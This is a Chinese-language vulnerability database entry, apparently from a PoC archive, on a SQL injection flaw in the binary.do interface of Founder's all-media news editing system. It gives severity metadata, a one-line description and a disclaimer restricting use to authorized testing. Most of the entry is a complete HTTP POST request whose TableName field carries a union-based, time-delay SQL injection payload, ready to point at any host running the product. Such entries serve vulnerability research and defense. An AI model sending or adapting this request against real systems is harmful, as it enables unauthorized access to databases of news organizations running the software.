---
title: 方正畅享全媒体新闻采编系统 binary.do sql注入漏洞
cve: ''
severity: 中危
type: Injection
vendor: 方正
product: 方正畅享全媒体新闻采编系统
published: '2024-07-26'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=753180
biupoc_url: https://poc.biu.life/ti/KMEYgiUkdZOJmQUr-UcdLNA0vgFpEVpUusdBm7e56udQXttfiN-IqxtfoUMT-AVU1aGW-0sJ_NPqTkL_PT-mQUrIJ4Ds_rOkOkJHZV4U-yMStqNHlRUhKh6B7uk
references: []
---

# 方正畅享全媒体新闻采编系统 binary.do sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KMEYgiUkdZOJmQUr-UcdLNA0vgFpEVpUusdBm7e56udQXttfiN-IqxtfoUMT-AVU1aGW-0sJ_NPqTkL_PT-mQUrIJ4Ds_rOkOkJHZV4U-yMStqNHlRUhKh6B7uk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Injection
- **影响产品**：方正畅享全媒体新闻采编系统
- **收录日期**：2024-07-26
- **PoC 状态**：Public

## 描述

方正畅享全媒体新闻采编系统存在sql注入漏洞，该漏洞是由于binary.do接口对用户发送的请求验证不当导致的。

## PoC

```http
POST /newsedit/newsplan/task/binary.do HTTP/1.1
Host: 
Content-Length: 176
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close

TableName=DOM_IMAGE+where+REFID%3D-1+union+select+%271%27%3B+WAITFOR+DELAY+%270%3A0%3A5%27%3Bselect+DOM_IMAGE+from+IMG_LARGE_PATH&FieldName=IMG_LARGE_PATH&KeyName=REFID&KeyID=1
```

独立文件：[`pocs/2024/2024_方正畅享全媒体新闻采编系统-binary-do-sql注入漏洞.http`](../../pocs/2024/2024_方正畅享全媒体新闻采编系统-binary-do-sql注入漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=753180
- 无
